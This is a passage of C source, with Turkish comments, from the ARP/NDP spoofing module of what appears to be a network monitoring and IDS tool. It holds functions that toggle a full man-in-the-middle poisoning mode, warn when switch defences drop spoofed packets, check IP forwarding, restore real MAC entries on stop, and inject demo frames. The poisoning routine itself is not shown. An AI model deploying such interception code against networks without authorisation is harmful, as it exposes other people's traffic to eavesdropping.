        t->mac_valid = (spoof_parse_mac(d->mac, t->mac) == 0);
        g_spoof_partner_count++;
    }
    spoof_journal_rebuild_locked();
    platform_mutex_unlock(&g_spoof_lock);
}

/* TAM MITM modunu ac/kapa (tek hedef izlerken hedef <-> tum partnerler) */
void arp_spoof_set_full_mitm(int enabled) {
    if (g_spoof_lock_init) platform_mutex_lock(&g_spoof_lock);
    g_full_mitm_mode = enabled ? 1 : 0;
    if (g_spoof_lock_init) spoof_journal_rebuild_locked();
    if (g_spoof_lock_init) platform_mutex_unlock(&g_spoof_lock);
    if (g_full_mitm_mode) {
        fprintf(stderr, "[ARP_SPOOF] TAM MITM: hedef <-> %d partner zehirlenecek\n",
                g_spoof_partner_count);
    }
}

int arp_spoof_get_full_mitm(void) {
    return g_full_mitm_mode;
}

int arp_spoof_get_partner_count(void) {
    spoof_lock_ensure_init();
    platform_mutex_lock(&g_spoof_lock);
    int n = g_spoof_partner_count;
    platform_mutex_unlock(&g_spoof_lock);
    return n;
}

int arp_spoof_dai_warning(void) {
    return g_dai_warning ? 1 : 0;
}

const char *arp_spoof_dai_warning_text(void) {
    return "DAI / Client Isolation suphesi: 5 sn icinde yonlendirilen tekil trafik "
           "gorulmedi; switch sahte ARP/NDP paketlerini dusuruyor olabilir. "
           "Pasif/SPAN moduna gecin.";
}

int arp_spoof_sent_restore_count(void) {
    return (int)g_restore_sent_total;
}

/* IPv4/IPv6 forwarding durumu (diagnostik): 1=acik, 0=kapali, -1=okunamadi */
int arp_spoof_ip_forward_status(void) {
    if (demo_is_active()) return 1;
    int v = -1;
    FILE *f = fopen("/proc/sys/net/ipv4/ip_forward", "r");
    if (f) {
        if (fscanf(f, "%d", &v) != 1) v = -1;
        fclose(f);
    }
    return v;
}

int arp_spoof_ipv6_forward_status(void) {
    if (demo_is_active()) return 1;
    int v = -1;
    FILE *f = fopen("/proc/sys/net/ipv6/conf/all/forwarding", "r");
    if (f) {
        if (fscanf(f, "%d", &v) != 1) v = -1;
        fclose(f);
    }
    return v;
}

void arp_spoof_stop(void) {
    if (!g_arp_spoof_running) return;
    g_arp_spoof_running = 0;

    if (demo_is_active()) {
        g_spoof_target_ip[0] = '\0';
        g_spoof_target_count = 0;
        g_spoof_partner_count = 0;
        g_full_mitm_mode = 0;
        g_dai_warning = 0;
        g_spoof_start_ms = 0;
        return;
    }

    /* Once jurnaldeki gercek MAC'leri 5 burst gonder (hizli restorasyon) */
    g_in_signal_restore = 1;
    spoof_signal_restore();
    g_in_signal_restore = 0;

    /* Join arp_spoof_loop cleanly before disabling ip_forward so victims never drop packets */
    if (atomic_exchange(&g_arp_thread_joinable, 0)) {
        platform_thread_join(g_arp_thread);
    } else {
        for (int i = 0; i < 200 && g_spoof_thread_alive; i++)
            platform_sleep_ms(10);
    }

    /* IP forwarding'i eski haline getir (IPv6 dahil) */
    disable_ip_forward();
    disable_ipv6_forward();

    g_spoof_target_ip[0] = '\0';
    g_spoof_target_count = 0;
    g_spoof_partner_count = 0;
    g_full_mitm_mode = 0;
    memset(g_spoof_partners, 0, sizeof(g_spoof_partners));
    g_target_last_seen = 0.0;
    g_gateway_mac_valid = 0;
    g_gateway_v6_valid = 0;
    g_gateway_v6_mac_valid = 0;
    g_dai_warning = 0;
    g_spoof_start_ms = 0;
    fprintf(stderr, "[ARP_SPOOF] Tamamen durduruldu.\n");
}

int arp_spoof_is_running(void) {
    return g_arp_spoof_running;
}

const char *arp_spoof_get_target(void) {
    return g_spoof_target_ip;
}

/* ===== Demo modu enjeksiyon & durum ===== */
void full_monitor_demo_set_active(int on, const char *iface,
                                  const char *own_mac, const char *own_ip) {
    spoof_lock_ensure_init();
    running = on ? 1 : 0;
    g_capture_mode = on ? 2 : 0;
    g_arp_spoof_running = on ? 1 : 0;
    g_spoof_target_count = on ? 10 : 0;
    if (iface && iface[0]) {
        strncpy(g_capture_opened_iface, iface, sizeof(g_capture_opened_iface) - 1);
        strncpy(g_spoof_iface, iface, sizeof(g_spoof_iface) - 1);
    }
    if (own_mac && own_mac[0] && spoof_parse_mac(own_mac, g_own_mac_mirror) == 0)
        g_own_mac_mirror_valid = 1;
    if (own_ip && own_ip[0]) {
        strncpy(g_own_ip_monitor, own_ip, sizeof(g_own_ip_monitor) - 1);
        g_own_ip_monitor_valid = 1;
    }
}

void full_monitor_demo_inject_frame(const unsigned char *data, int caplen, double ts) {
    if (!initialized || !data || caplen <= 0) return;
    PacketRecord pkt;
    if (!full_monitor_dissect_frame(DLT_EN10MB, data, caplen, &pkt)) return;
    pkt.timestamp = ts;
    passive_discovery_observe_frame(PD_DLT_EN10MB, data, caplen, ts);

    platform_mutex_lock(&global_lock);
    if (!g_live_held && pkt_buf_ensure_locked() == 0) {
        pkt.packet_number = total_captured + 1;
        packet_record_copy(&packet_buffer[write_idx], &pkt);
        write_idx = (write_idx + 1) % g_pkt_buf_cap;
        total_captured++;
        if (packet_count < g_pkt_buf_cap) packet_count++;
        stats.total = total_captured;
    }
    platform_mutex_unlock(&global_lock);

    act_note(&pkt);
    atlas_ingest_packet(&pkt);
    ids_demo_count_packet();
}

